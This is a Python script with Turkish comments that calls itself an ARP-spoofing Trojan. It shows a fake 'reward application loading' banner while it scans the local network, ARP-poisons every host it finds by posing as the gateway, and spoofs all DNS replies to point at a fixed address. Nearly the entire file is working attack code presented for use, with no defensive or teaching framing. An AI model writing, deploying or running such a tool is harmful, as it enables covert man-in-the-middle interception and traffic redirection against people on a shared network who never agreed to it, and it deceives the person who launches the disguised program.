#!/usr/bin/env python3
# Windows uyumlu ARP Spoofing Truva Atı
import subprocess
import time
import os
import sys
import re
import threading
from scapy.all import Ether, ARP, sendp, srp, get_if_hwaddr, get_if_list, conf, sniff, IP, UDP, DNS, DNSQR, DNSRR, send

GATEWAY_IP = "192.168.1.1"
DEFAULT_GATEWAY_MAC = "b8:d5:26:e8:63:70"

def get_default_interface():
    """Windows'ta varsayılan arayüzü bulur."""
    try:
        interfaces = get_if_list()
        for iface in interfaces:
            try:
                mac = get_if_hwaddr(iface)
                if mac and mac != "00:00:00:00:00:00" and not mac.startswith("00"):
                    print(f"[*] Arayüz: {iface} ({mac})")
                    return iface
            except:
                pass
        return interfaces[0] if interfaces else None
    except Exception as e:
        print(f"[!] Arayüz hatası: {e}")
        return None

def scan_network(iface):
    """Ağdaki cihazları tarar."""
    print("[*] Ağ taranıyor...")
    devices = []
    try:
        ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst="192.168.1.0/24"), 
                     timeout=3, iface=iface, verbose=False)
        for _, rcv in ans:
            if rcv.psrc != GATEWAY_IP:
                devices.append({'ip': rcv.psrc, 'mac': rcv[Ether].src.lower()})
    except:
        pass
    return devices

def arp_spoof(target_ip, target_mac, iface, attacker_mac):
    """Hedefe sürekli ARP zehirleme yapar."""
    print(f"[*] ARP Spoofing: {target_ip} ({target_mac})")
    packet = Ether(dst=target_mac, src=attacker_mac) / ARP(
        op=2, pdst=target_ip, hwdst=target_mac, psrc=GATEWAY_IP, hwsrc=attacker_mac
    )
    while True:
        try:
            sendp(packet, iface=iface, verbose=False, promisc=False)
        except:
            pass
        time.sleep(0.5)

def dns_spoof(packet, iface, fake_ip):
    """DNS sorgularını yakalar ve sahte yanıt verir."""
    try:
        if packet.haslayer(DNSQR) and packet[DNS].qr == 0:
            queried = packet[DNSQR].qname.decode().strip('.')
            print(f"[+] DNS Yakalandı: {queried}")
            spoofed = (
                IP(src=packet[IP].dst, dst=packet[IP].src) /
                UDP(sport=53, dport=packet[UDP].sport) /
                DNS(id=packet[DNS].id, qr=1, aa=1, qd=packet[DNS].qd,
                    an=DNSRR(rrname=packet[DNSQR].qname, rdata=fake_ip))
            )
            send(spoofed, iface=iface, verbose=0)
    except:
        pass

def main():
    conf.verb = 0
    
    print("=" * 50)
    print("   ÖDÜL UYGULAMASI YÜKLENİYOR...")
    print("   Lütfen bekleyin...")
    print("=" * 50)
    time.sleep(3)
    
    iface = get_default_interface()
    if not iface:
        print("[!] Ağ arayüzü bulunamadı.")
        sys.exit(1)
    
    attacker_mac = get_if_hwaddr(iface)
    print(f"[*] Saldırgan MAC: {attacker_mac}")
    
    devices = scan_network(iface)
    if len(devices) == 0:
        print("[!] Ağda hedef bulunamadı.")
        sys.exit(1)
    
    print(f"[+] {len(devices)} cihaz bulundu.")
    for dev in devices:
        print(f"    - {dev['ip']} ({dev['mac']})")
    
    print("\n[*] Tüm cihazlara ARP Spoofing başlatılıyor...")
    threads = []
    for dev in devices:
        t = threading.Thread(target=arp_spoof, args=(dev['ip'], dev['mac'], iface, attacker_mac))
        t.daemon = True
        t.start()
        threads.append(t)
        print(f"[+] Saldırı başladı: {dev['ip']}")
    
    print("[*] DNS Spoofer başlatılıyor...")
    dns_thread = threading.Thread(
        target=lambda: sniff(iface=iface, filter="udp port 53", 
                             prn=lambda p: dns_spoof(p, iface, "192.168.1.100"), store=0)
    )
    dns_thread.daemon = True
    dns_thread.start()
    
    print("\n[+] TÜM SALDIRILAR AKTİF. (Ctrl+C ile durdur)")
    
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n[*] Saldırı durduruldu. Ağ onarılıyor...")
        for dev in devices:
            try:
                for _ in range(5):
                    sendp(Ether(dst=dev['mac'], src=attacker_mac) / ARP(
                        op=2, pdst=dev['ip'], hwdst=dev['mac'],
                        psrc=GATEWAY_IP, hwsrc=DEFAULT_GATEWAY_MAC
                    ), iface=iface, verbose=False, promisc=False)
                    time.sleep(0.1)
            except:
                pass
        print("[+] Ağ onarıldı.")
        sys.exit(0)

if __name__ == "__main__":
    main()
